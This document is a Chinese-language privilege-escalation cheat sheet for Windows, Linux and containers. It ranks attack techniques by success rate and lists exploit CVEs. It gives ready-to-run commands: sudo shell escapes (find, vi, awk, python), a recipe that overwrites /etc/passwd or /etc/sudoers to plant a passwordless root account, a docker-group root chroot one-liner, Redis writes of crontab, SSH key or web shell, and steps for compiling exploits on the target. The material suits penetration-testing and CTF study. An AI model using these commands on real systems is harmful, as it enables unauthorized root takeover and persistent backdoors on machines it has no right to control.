# 近3年高概率提权速查(2023-2026)

> 按"成功概率"排序。配置类手法永远优先于内核漏洞(不依赖补丁、不蓝屏、审计动静小)。
> 内核 exp 一律最后尝试,先跑存活探针,注意蓝屏风险与"目标机编译"(Linux)。
> CVE 细节随补丁失效,实战前先用 wesng / linux-exploit-suggester / searchsploit 与目标实时比对。

## 0. 使用顺序(万能套路)

```
1. 先看配置:whoami /priv · sudo -l · SUID · 可写服务/计划任务 → 一碰一个准
2. 再看凭据:history · 配置文件 · 浏览器/DPAPI · 数据库账号 → 横向/复用
3. 后看漏洞:补丁比对(wesng/les.sh) → 选 exp → 目标机编译(Linux) → 带止损执行
4. 容器/云:docker 组 · kubelet 匿名 · NFS no_root_squash
```

---

# 一、Windows 提权

## 1. 高概率手法(非漏洞,优先试)

| 手法 | 触发条件 | 结果 | 概率 | 备注 |
|---|---|---|---|---|
| 土豆家族(令牌模拟) | whoami /priv 有 SeImpersonate/SeAssignPrimaryToken(服务/IIS/apppool 权限常见) | SYSTEM | ★★★★★ | GodPotato 首选;JuicyPotato 已废(Win10 1809+ 失效) |
| 服务错误配置 | sc qc 枚举:未加引号路径 / 服务二进制可写 / 服务目录可写 | SYSTEM | ★★★★ | 替换 exe 或 DLL 劫持,重启服务触发 |
| AlwaysInstallElevated | 两个注册表项=1 | SYSTEM | ★★★★★(遇到必成) | 少见,但一见一个准;msiexec 装恶意 MSI |
| 计划任务可写 | schtasks /query + 检查脚本可写 | SYSTEM | ★★★ | 修改后等触发 |
| UACME(Akagi 23/41/61) | 管理员组成员但受限(钓鱼/本地用户场景) | 高权限令牌 | ★★★★ | com 接口法优先(动注册表会被杀软拦) |
| Token 窃取/复制 | SeDebugPrivilege 或已 SYSTEM | SYSTEM | ★★★ | meterpreter steal_token / 进程注入 |
| 凭据挖掘 | 可读 SAM/DPAPI/浏览器/配置文件 | 管理员/域凭据 | ★★★★ | 权限不够时配合土豆 |

### 1.1 土豆家族(2023-2026 实战主力)

| 工具 | 适用系统 | 说明 |
|---|---|---|
| GodPotato | Win10/11、Server 2012R2~2022 全覆盖 | 实战首选,一条命令提权 |
| EfsPotato | Win10/11、Server 2012R2~2022 | 2023 年火,基于 EFS 服务 RPC |
| SigmaPotato | Win10/11、Server 2019/2022 | EfsPotato 改进版,流量特征小、免杀友好(2024 火) |
| JuicyPotatoNG | Win Server 2008~2019 | 老系统;原版 JuicyPotato 2019 后已废 |
| PrintSpoofer | Win Server 2016/2019 | 老牌,Printer 服务方式 |
| SweetPotato | 全系 | 国产整合,备选 |

### 1.2 服务错误配置三连

```cmd
wmic service get name,displayname,pathname | findstr /i /v "C:\\Windows" | findstr /i /v \"
icacls "服务路径"            # 看 Users/Everyone 有无 W
sc qc <服务名>
```

## 2. 热门 CVE(2023-2025,按年份)

| CVE | 组件/类型 | 适用 | 热度 | 备注 |
|---|---|---|---|---|
| CVE-2023-21768 | win32k 内核提权 | Win11/Server 2022 | ★★★★ | 2023-01,当年实战热门 |
| CVE-2023-28252 | CLFS 日志提权 | Win10/11/Server | ★★★★ | 2023-04,曾被勒索组织使用 |
| CVE-2023-36802 | MSKSSRV.SYS 流代理 | Win10/11/Server 2022 | ★★★★ | 2023-09,稳定 PoC 多 |
| CVE-2024-21338 | 内核提权 | Win10/11 | ★★★★ | 2024-02 火 |
| CVE-2024-26169 | Windows Error Reporting | Server 2019/2022 | ★★★★ | 2024-06,勒索组织常用,较稳 |
| CVE-2024-30088 | 内核提权 | Win10/11/Server 2022 | ★★★★ | 2024-06 火 |
| CVE-2024-38193 | afd.sys 内核提权 | Win11/Server 2022 | ★★★★★ | 2024-08,2024 年最火之一 |
| CVE-2025-* | — | — | — | wesng --impact "Elevation of Privilege" --exploits-only 实时比对 |

## 3. 数据库/中间件侧(拿服务账号后叠土豆)

| 途径 | 条件 | 说明 |
|---|---|---|
| MSSQL xp_cmdshell | sa 或 sysadmin | 老系统默认开;拿到的是 SQL 服务权限→叠土豆 |
| MySQL UDF | root + secure_file_priv 为空 | 5.5 前常见 |
| Redis 未授权 | 6379 无密码 | 写 crontab / ssh key / web shell,内网高发 |
| WebLogic/Tomcat 部署 | 后台弱口令 | 部署 war/jsp → 服务权限 |

---

# 二、Linux 提权

## 1. 高概率手法(配置/滥用类)

| 手法 | 触发条件 | 结果 | 概率 |
|---|---|---|---|
| sudo 滥用 | sudo -l 有可执行项 | root | ★★★★★ |
| SUID 滥用 | find / -perm -u=s -type f 命中可用项 | root | ★★★★ |
| 可写定时任务 | /etc/crontab、cron.d、cron.daily 可写 | root | ★★★★ |
| Docker 组/socket | 属 docker 组或挂载 socket | root | ★★★★★(容器场景) |
| capabilities | getcap 命中 cap_setuid | root | ★★★★ |
| NFS no_root_squash | 可写 NFS 导出 | root | ★★★ |
| 可写 /etc/passwd(或可 sudo cp/mv) | 文件可写 / sudo cp/mv | root | ★★★★★ |
| LD_PRELOAD + sudo | sudo 可执行 + 可写源码 | root | ★★★ |
| tmux/screen 劫持 | 可读 root 的 socket | root | ★★★ |

### 1.1 GTFOBins 常用(命中即提)

```bash
sudo find / -exec /bin/sh \;                # find
sudo vi -c '!sh'                            # vi/vim
sudo awk 'BEGIN {system("/bin/sh")}'        # awk
sudo man passwd  然后 !/bin/bash            # man
sudo nmap --interactive  然后 !sh           # nmap(老版本)
sudo python -c 'import os;os.system("/bin/sh")'   # python/perl/ruby/php
./bash -p                                    # bash 带 SUID
sudo tcpdump -ln -i eth0 -w /dev/null -W 1 -G 1 -z /tmp/.t -Z root   # tcpdump
```

### 1.2 cp/mv 覆盖提权(/etc/passwd 与 /etc/sudoers)

```bash
# 1) 构造恶意 passwd 行(root 的 uid=0,密码 toor)
openssl passwd -1 -salt des toor                  # 生成 $1$des$xxx 哈希
echo 'des:$1$des$xxx:0:0:root:/root:/bin/bash' > /tmp/passwd
# 2) 有写权限或 sudo cp/mv 时覆盖
sudo cp /tmp/passwd /etc/passwd   # 或 sudo mv
# 3) 切换
su des      # 密码 toor → root

# 变种:覆盖 /etc/sudoers,直接拿无密码 sudo
echo 'des ALL=(ALL:ALL) NOPASSWD:ALL' > /tmp/sudoers
sudo cp /tmp/sudoers /etc/sudoers && sudo su
```

## 2. 热门 CVE(2023-2025)

| CVE | 组件 | 适用 | 热度 | 备注 |
|---|---|---|---|---|
| CVE-2021-4034 | pkexec(polkit) | 2022 前老系统 | ★★★★★ | 一条命令提权,老系统仍中招 |
| CVE-2022-0847 | 脏管道 | 内核 <5.16.11 | ★★★★ | 2022 爆出,老系统仍大量可用 |
| CVE-2023-0386 | overlayfs | Ubuntu 20.04/22.04 | ★★★★ | 2023-03 |
| CVE-2023-32233 | nftables | Ubuntu 22.04 | ★★★★ | 2023-05 |
| CVE-2023-2640/32629 | overlayfs(Ubuntu) | Ubuntu 22.04/23.04 | ★★★★ | 2023-07 |
| CVE-2024-1086 | nftables 0day | 内核 3.15~6.6 | ★★★★★ | 2024 年最火,Ubuntu/Kali 大量中招 |
| CVE-2026-31431 | algif_aead 内核提权(Copy Fail) | 内核 4.14~6.19 未打补丁 | ★★★★★ | 2026-04 披露,短 Python 即提权,可容器逃逸,详见 2.1 |
| CVE-2025-* | — | — | — | les.sh / searchsploit 实时比对 |

### 2.1 Copy Fail(CVE-2026-31431)——2026 最火 Linux 提权洞

- 类型:内核 crypto algif_aead(AF_ALG 套接字 AEAD 的 in-place 复制缺陷)
- 披露:2026-04-22 发布(MITRE),代号 Copy Fail;引入于 commit 72548b093ee3,潜伏近 9 年
- 影响范围:内核 4.14 ~ 6.19(未打补丁的 stable 分支全受影响)
- 已修复版本:5.10.254 / 5.15.204 / 6.1.170 / 6.6.137 / 6.12.85 / 6.18.22 / 6.19.12
- 触发条件:本地普通用户 + 内核启用 CRYPTO_USER_API_AEAD;经 AF_ALG socket syscalls
  (socket/bind/setsockopt/accept/sendmsg/recvmsg)驱动,无需 CAP_SYS_ADMIN
- 危害:普通用户 → root;公开披露称约 732 字节 Python 脚本稳定提权,且可容器逃逸、
  击穿 Kubernetes 隔离边界(CVSS 3.1 = 7.8 HIGH,AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H)
- 实战打法:uname -r 判版本 → 命中 4.14~6.19 且未升级 → 上传 PoC 执行 → id 验证 euid=0
- 优先级:高于传统内核 exp(公开 PoC 稳定、蓝屏风险低),2026 下半年内网/靶机第一优先试
- 修复提交:git.kernel.org/stable/c/893d22e0135f / 19d43105a97b(及 6 个 stable backport)
- 注意:2025 后的内核主线(6.20+/7.0)已不受影响;已打补丁系统直接跳过,别浪费时间

> Linux exp 必须目标机编译(发行版环境差异大),不要本地编译后上传。
> 流程:uname -a → les.sh → searchsploit 对应发行版 → wget 源码 → gcc/make → 执行。

## 3. 容器/云侧(2023-2026 高发)

| 场景 | 条件 | 打法 |
|---|---|---|
| docker 组 | id 含 docker | docker run -v /:/mnt --privileged -it alpine chroot /mnt sh |
| docker.sock 挂载 | 容器内有 socket | API 建特权容器 |
| 特权容器 | cap 全量 | cgroup release_agent 逃逸 / nsenter |
| kubelet 匿名 | 10250/10255 无认证 | curl 到 node 任意容器执行 |
| Redis 未授权 | 6379 | 写 crontab/ssh key |

---

# 三、自动化配套

```bash
# Windows 补丁比对
python3 wes.py systeminfo.txt --impact "Elevation of Privilege" --exploits-only
# Linux 漏洞建议
./linux-exploit-suggester.sh
searchsploit Ubuntu 22.04
# 一键扫描工具(实战兜底)
./traitor-amd64 -p
```
